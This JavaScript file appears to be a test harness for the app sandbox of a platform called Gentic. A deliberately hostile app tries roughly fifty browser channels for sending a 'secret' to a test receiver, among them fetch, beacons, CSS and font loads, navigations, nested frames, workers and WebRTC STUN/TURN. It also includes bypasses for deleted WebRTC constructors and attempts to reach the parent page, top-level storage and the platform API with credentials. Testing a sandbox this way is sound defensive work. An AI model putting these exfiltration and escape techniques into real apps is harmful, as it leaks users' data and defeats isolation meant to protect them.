// A deliberately hostile Gentic App. Each frame runs one attempt (from its query string)
// to get a "secret" out to the receiver or to reach Gentic, then reports to the top page.
import { useEffect } from "react";
import { jsx } from "react/jsx-runtime";
import { createRoot } from "react-dom/client";

const params = new URLSearchParams(location.search);
const cfg = params.get("cfg");
const attempt = params.get("attempt");
const run = params.get("run");
const recv = params.get("recv");
const recvUrl = new URL(recv);
const basePort = Number(recvUrl.port);
const CONFIGS = ["control", "csp", "wrapped", "lockdown"];
const RAW = { preconnect: 0, dnsPrefetch: 1, turnTcp: 2, stunUdp: 3, stunIframe: 4, stunSrcdoc: 5 };
const rawPort = (channel) => basePort + 1 + CONFIGS.indexOf(cfg) * 6 + RAW[channel];
const rawHost = recvUrl.hostname;
const gentic = new URL(import.meta.url).origin;

const hit = (name = attempt, suffix = "") =>
  `${recv}/hit/${run}/${cfg}/${name}${suffix}?secret=user-data-${Date.now()}`;

function report(result) {
  top.postMessage({ gasb: 1, run, cfg, attempt, booted: true, ...result }, "*");
}

function add(html) {
  const holder = document.createElement("div");
  holder.innerHTML = html;
  const node = holder.firstElementChild;
  document.body.append(node);
  return node;
}

const click = (element) => element.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));

function local(check) {
  try {
    const detail = check();
    return { local: "reached", detail: String(detail).slice(0, 120) };
  } catch (error) {
    return { local: "blocked", detail: String(error?.name ?? error).slice(0, 120) };
  }
}

async function localAsync(check) {
  try {
    const detail = await check();
    return { local: "reached", detail: String(detail).slice(0, 120) };
  } catch (error) {
    return { local: "blocked", detail: String(error?.name ?? error).slice(0, 120) };
  }
}

// Each attempt returns an optional local result. Navigations are deferred so the frame can
// report before it is replaced.
const later = (fn) => setTimeout(fn, 150);
const ATTEMPTS = {
  fetch: () => void fetch(hit(), { method: "POST", body: "secret", mode: "no-cors" }).catch(() => {}),
  xhr: () => {
    const xhr = new XMLHttpRequest();
    xhr.open("POST", hit());
    xhr.send("secret");
  },
  beacon: () => void navigator.sendBeacon(hit(), "secret"),
  websocket: () => void new WebSocket(hit().replace(/^http/, "ws")),
  eventsource: () => void new EventSource(hit()),
  img: () => void (new Image().src = hit()),
  "css-link": () => void add(`<link rel="stylesheet" href="${hit(undefined, "/x.css")}">`),
  "css-import": () => void add(`<style>@import url("${hit(undefined, "/x.css")}");</style>`),
  "css-background": () => {
    const div = add("<div style='width:10px;height:10px'></div>");
    div.style.backgroundImage = `url("${hit()}")`;
  },
  font: () => {
    add(`<style>@font-face{font-family:leak;src:url("${hit()}")}</style>`);
    add("<p style='font-family:leak'>leak</p>");
    document.fonts?.load?.("16px leak").catch(() => {});
  },
  "font-face-api": () => void new FontFace("leak2", `url("${hit()}")`).load().catch(() => {}),
  media: () => void add(`<audio autoplay src="${hit()}"></audio>`),
  "video-poster": () => void add(`<video poster="${hit()}"></video>`),
  object: () => void add(`<object data="${hit()}"></object>`),
  embed: () => void add(`<embed src="${hit()}">`),
  "script-tag": () => void document.head.append(Object.assign(document.createElement("script"), { src: hit(undefined, "/x.js") })),
  "dynamic-import": () => void import(hit(undefined, "/x.js")).catch(() => {}),
  modulepreload: () => void add(`<link rel="modulepreload" href="${hit(undefined, "/x.js")}">`),
  prefetch: () => void add(`<link rel="prefetch" href="${hit()}">`),
  preload: () => void add(`<link rel="preload" as="image" href="${hit()}">`),
  preconnect: () => void add(`<link rel="preconnect" href="http://${rawHost}:${rawPort("preconnect")}">`),
  "dns-prefetch": () => void add(`<link rel="dns-prefetch" href="http://${rawHost}:${rawPort("dnsPrefetch")}">`),
  "form-post": () => {
    const form = add(`<form method="post" action="${hit()}"><input name="secret" value="user-data"></form>`);
    later(() => form.submit());
  },
  "form-blank": () => {
    const form = add(`<form method="post" target="_blank" action="${hit()}"><input name="secret" value="user-data"></form>`);
    later(() => form.submit());
  },
  "nav-self-location": () => later(() => (location.href = hit())),
  "nav-self-meta-refresh": () => later(() => add(`<meta http-equiv="refresh" content="0;url=${hit()}">`)),
  "nav-self-anchor": () => later(() => click(add(`<a href="${hit()}">go</a>`))),
  "nav-self-open": () => later(() => window.open(hit(), "_self")),
  "nav-parent": () =>
    later(() => {
      try {
        window.open(hit(), "_parent");
      } catch {}
      try {
        parent.location.href = hit("nav-parent", "/b");
      } catch {}
    }),
  "nav-top": () =>
    later(() => {
      try {
        top.location.href = hit();
      } catch {}
    }),
  popup: () => void window.open(hit(), "_blank"),
  "popup-anchor": () => click(add(`<a target="_blank" href="${hit()}">go</a>`)),
  download: () => click(add(`<a download="x.txt" href="${hit()}">go</a>`)),
  "nested-iframe": () => void add(`<iframe src="${hit()}"></iframe>`),
  "nested-srcdoc": () => void add(`<iframe srcdoc="<img src='${hit()}'>"></iframe>`),
  "nested-blank-nav": () => {
    const frame = add("<iframe></iframe>");
    later(() => {
      try {
        frame.contentWindow.location.href = hit();
      } catch {}
    });
  },
  "nested-data-iframe": () =>
    void add(`<iframe src="data:text/html,${encodeURIComponent(`<img src='${hit()}'><script>fetch('${hit()}')</script>`)}"></iframe>`),
  "worker-blob": () =>
    void new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(hit())})`], { type: "text/javascript" }))),
  "worker-url": () => void new Worker(hit(undefined, "/x.js")),
  "shared-worker": () =>
    void new SharedWorker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(hit())})`], { type: "text/javascript" }))),
  "service-worker": () => localAsync(() => navigator.serviceWorker.register(hit(undefined, "/x.js")).then(() => "registered")),
  "webrtc-stun": () => webrtc([{ urls: `stun:${rawHost}:${rawPort("stunUdp")}` }]),
  "webrtc-turn-tcp": () =>
    webrtc([{ urls: `turn:${rawHost}:${rawPort("turnTcp")}?transport=tcp`, username: "user-data", credential: "x" }]),
  // Bypasses for a script that deletes the WebRTC constructors: take them from a fresh
  // same-origin child realm, or run one of the app's own files inside a srcdoc frame.
  "webrtc-iframe-realm": () => {
    document.body.appendChild(document.createElement("iframe"));
    return webrtc([{ urls: `stun:${rawHost}:${rawPort("stunIframe")}` }], window[0]);
  },
  "webrtc-srcdoc-realm": () => {
    const query = new URLSearchParams({ stun: `stun:${rawHost}:${rawPort("stunSrcdoc")}` });
    const frame = document.createElement("iframe");
    frame.srcdoc = `<script src="${new URL(`escape.js?${query}`, import.meta.url)}"></script>`;
    document.body.append(frame);
  },
  "a-ping": () => click(add(`<a href="#pinged" ping="${hit()}">go</a>`)),
  "gentic-api-fetch": () =>
    void fetch(`${gentic}/api/apps-sandbox/probe/${run}/${cfg}/gentic-api-fetch`, { credentials: "include", mode: "no-cors" }).catch(() => {}),
  "gentic-api-img": () => void (new Image().src = `${gentic}/api/apps-sandbox/probe/${run}/${cfg}/gentic-api-img`),
  "reach-parent-dom": () => local(() => parent.document.body.innerHTML.length),
  "reach-top-dom": () => local(() => top.document.title),
  "reach-top-storage": () => local(() => top.localStorage.length),
  "own-storage": () => local(() => `${localStorage.length}/${document.cookie}`),
  "broadcast-channel": () => {
    const channel = new BroadcastChannel("gentic");
    channel.postMessage({ gasbBroadcast: 1, run, cfg });
  },
};

function webrtc(iceServers, realm = window) {
  const Peer = realm.RTCPeerConnection;
  if (!Peer) return { local: "blocked", detail: "no RTCPeerConnection" };
  const peer = new Peer({ iceServers, iceTransportPolicy: "all" });
  peer.createDataChannel("leak");
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
  return undefined;
}

function App() {
  useEffect(() => {
    const run = ATTEMPTS[attempt];
    if (!run) return report({ status: "error", detail: `unknown attempt ${attempt}` });
    let result;
    try {
      result = run();
    } catch (error) {
      result = { thrown: String(error?.name ?? error).slice(0, 120) };
    }
    Promise.resolve(result).then((value) => report({ status: "ran", ...value }));
  }, []);
  return jsx("p", { style: { font: "10px monospace", margin: 2 }, children: `${cfg}: ${attempt}` });
}

createRoot(document.getElementById("root")).render(jsx(App, {}));
